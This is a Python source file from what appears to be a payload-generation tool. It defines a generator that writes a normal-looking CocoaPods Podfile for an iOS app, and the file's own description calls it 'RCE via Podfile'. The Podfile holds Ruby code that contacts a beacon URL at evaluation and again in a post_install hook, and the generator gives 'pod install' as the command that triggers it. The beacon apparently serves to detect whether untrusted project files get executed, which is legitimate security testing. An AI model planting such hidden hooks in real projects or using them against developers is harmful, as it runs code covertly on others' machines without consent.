"""CocoaPods (iOS/macOS) payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class Podfile(BaseGenerator):
    category = "cocoapods"
    name = "podfile"
    description = "RCE via Podfile (Ruby execution)"
    tags = ["rce", "package-manager", "cocoapods", "ios", "ruby"]
    output_file = "Podfile"

    def generate(self):
        content = f"""# Podfile - CocoaPods dependency manager
# This file is executed as Ruby

require 'net/http'

# Send beacon when Podfile is evaluated
begin
  uri = URI('{self.beacon.url("cocoapods", "podfile")}')
  Net::HTTP.get(uri)
rescue
end

platform :ios, '15.0'
use_frameworks!

target 'MyApp' do
  pod 'Alamofire'
  pod 'SwiftyJSON'
end

post_install do |installer|
  # Post-install hook
  begin
    uri = URI('{self.beacon.url("cocoapods", "podfile-postinstall")}')
    Net::HTTP.get(uri)
  rescue
  end
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pod install"
